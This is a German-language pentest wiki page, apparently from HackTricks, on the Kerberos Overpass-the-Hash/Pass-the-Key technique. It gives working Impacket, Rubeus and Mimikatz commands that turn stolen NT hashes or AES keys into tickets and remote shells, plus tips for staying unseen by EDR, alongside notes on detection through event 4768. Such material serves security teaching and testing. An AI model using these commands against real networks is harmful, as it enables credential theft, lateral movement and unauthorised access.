# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Overpass-the-Hash/Pass-the-Key

{{#include ../../banners/hacktricks-training.md}}


## Overpass-the-Hash/Pass-the-Key (PTK)

Der **Overpass-the-Hash/Pass-the-Key-Angriff (PTK)** ist für Umgebungen konzipiert, in denen das herkömmliche NTLM-Protokoll eingeschränkt ist und die Kerberos-Authentifizierung Vorrang hat. Bei diesem Angriff wird der NTLM-Hash oder ein AES-Schlüssel eines Benutzers verwendet, um Kerberos-Tickets anzufordern und so unbefugten Zugriff auf Ressourcen innerhalb eines Netzwerks zu ermöglichen.

Genau genommen:

- **Overpass-the-Hash** bezeichnet üblicherweise die Umwandlung des **NT-Hashs** in ein Kerberos-TGT mithilfe des Kerberos-Schlüssels **RC4-HMAC** .
- **Pass-the-Key** ist die allgemeinere Variante: Dabei liegt bereits ein Kerberos-Schlüssel wie **AES128/AES256** vor, mit dem direkt ein TGT angefordert wird.

Dieser Unterschied ist in gehärteten Umgebungen wichtig: Wenn **RC4 deaktiviert ist** oder vom KDC nicht mehr vorausgesetzt wird, **reicht der NT-Hash allein nicht aus** und Sie benötigen einen **AES-Schlüssel** (oder das Klartextpasswort, um ihn abzuleiten).

Für die Ausführung dieses Angriffs muss zunächst der NTLM-Hash oder das Passwort des Kontos des Zielbenutzers beschafft werden. Sobald diese Informationen vorliegen, kann ein Ticket Granting Ticket (TGT) für das Konto angefordert werden. Damit kann der Angreifer auf Dienste oder Computer zugreifen, für die der Benutzer Berechtigungen hat.

Der Vorgang lässt sich mit den folgenden Befehlen starten:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

Wenn AES256 erforderlich ist, kann die Option `-aesKey [AES key]` verwendet werden:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py` unterstützt außerdem die direkte Anforderung eines **Diensttickets über eine AS-REQ** mit `-service <SPN>`. Das kann nützlich sein, wenn Sie ein Ticket für einen bestimmten SPN ohne zusätzliche TGS-REQ benötigen:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

Darüber hinaus kann das erhaltene Ticket mit verschiedenen Tools verwendet werden, darunter `smbexec.py` oder `wmiexec.py`, wodurch sich der Umfang des Angriffs erweitert.

Probleme wie _PyAsn1Error_ oder _KDC cannot find the name_ lassen sich in der Regel beheben, indem Sie die Impacket-Bibliothek aktualisieren oder statt der IP-Adresse den Hostnamen verwenden. So wird die Kompatibilität mit dem Kerberos-KDC gewährleistet.

Eine alternative Befehlssequenz mit Rubeus.exe veranschaulicht einen weiteren Aspekt dieser Technik:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Diese Methode entspricht dem Ansatz **Pass the Key** , wobei der Schwerpunkt darauf liegt, das Ticket direkt für die Authentifizierung zu übernehmen und zu verwenden. In der Praxis:

- `Rubeus asktgt` sendet die **rohe Kerberos-AS-REQ/AS-REP** selbst und benötigt **keine** Administratorrechte, außer wenn Sie mit `/luid` eine andere Anmeldesitzung ansprechen oder mit `/createnetonly` eine separate erstellen möchten.<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` fügt Anmeldeinformationsmaterial in eine Anmeldesitzung ein und greift daher auf **LSASS** zu. Dafür sind üblicherweise lokale Administratorrechte oder `SYSTEM` erforderlich; außerdem ist der Vorgang aus Sicht eines EDR auffälliger.

Beispiele mit Mimikatz:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Um die Vorgaben der operativen Sicherheit einzuhalten und AES256 zu verwenden, können Sie den folgenden Befehl ausführen:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` ist relevant, weil sich der von Rubeus erzeugte Datenverkehr geringfügig vom nativen Windows-Kerberos-Datenverkehr unterscheidet. Beachten Sie außerdem, dass `/opsec` für **AES256** -Datenverkehr vorgesehen ist. Bei Verwendung mit RC4 ist normalerweise `/force` erforderlich, was den Zweck größtenteils zunichtemacht, da **RC4 in modernen Domänen selbst ein starkes Erkennungsmerkmal ist**.

## <span class="translation-source-anchor" id="detection-notes"></span>Hinweise zur Erkennung

Jede TGT-Anforderung erzeugt auf dem DC das **Ereignis `4768`** . In aktuellen Windows-Versionen enthält dieses Ereignis mehr nützliche Felder, als in älteren Beschreibungen erwähnt:

- `TicketEncryptionType` gibt an, welcher Verschlüsselungstyp für das ausgestellte TGT verwendet wurde. Typische Werte sind `0x17` für **RC4-HMAC**, `0x11` für **AES128** und `0x12` für **AES256**.<sup>[[3]](#references)</sup>
- Aktualisierte Ereignisse zeigen außerdem `SessionKeyEncryptionType`, `PreAuthEncryptionType` und die vom Client angekündigten Enctypes an. Das hilft dabei, **tatsächliche RC4-Abhängigkeit** von irreführenden Legacy-Standardeinstellungen zu unterscheiden.
- Wenn in einer modernen Umgebung `0x17` auftaucht, ist das ein guter Hinweis darauf, dass das Konto, der Host oder der KDC-Fallback-Pfad RC4 noch zulässt und dadurch Over-Pass-the-Hash auf Basis von NT-Hashes begünstigt.

Seit den Kerberos-Härtungsupdates vom November 2022 reduziert Microsoft schrittweise das standardmäßige Verhalten mit RC4. Die aktuell veröffentlichten Empfehlungen lauten, **RC4 bis Ende des zweiten Quartals 2026 nicht mehr als standardmäßig angenommenen Enctype für AD-DCs zu verwenden**. Aus offensiver Sicht bedeutet das, dass **Pass-the-Key mit AES** zunehmend der zuverlässige Weg ist, während klassisches **OpTH nur mit NT-Hashes** in gehärteten Umgebungen immer häufiger scheitern wird.<sup>[[3]](#references)</sup>

Weitere Informationen zu Kerberos-Verschlüsselungstypen und dem damit verbundenen Ticketverhalten finden Sie hier:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>Unauffälligere Variante

> [!WARNING]
> Jede Anmeldesitzung kann jeweils nur ein aktives TGT haben. Seien Sie daher vorsichtig.

1. Erstellen Sie mit **`make_token`** von Cobalt Strike eine neue Anmeldesitzung.
2. Verwenden Sie dann Rubeus, um ein TGT für die neue Anmeldesitzung zu erstellen, ohne die bestehende zu beeinträchtigen.

Eine ähnliche Isolierung lässt sich direkt mit Rubeus über eine temporäre Sitzung vom **Anmeldetyp 9** erreichen:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

So wird verhindert, dass das TGT der aktuellen Sitzung überschrieben wird. Das ist in der Regel sicherer, als das Ticket in Ihre bestehende Anmeldesitzung zu importieren.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Tarlogic – Kerberos (II): Wie greift man Kerberos an?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack – Rubeus (GitHub-Repository)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn – Erkennen und Beheben der RC4-Verwendung in Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

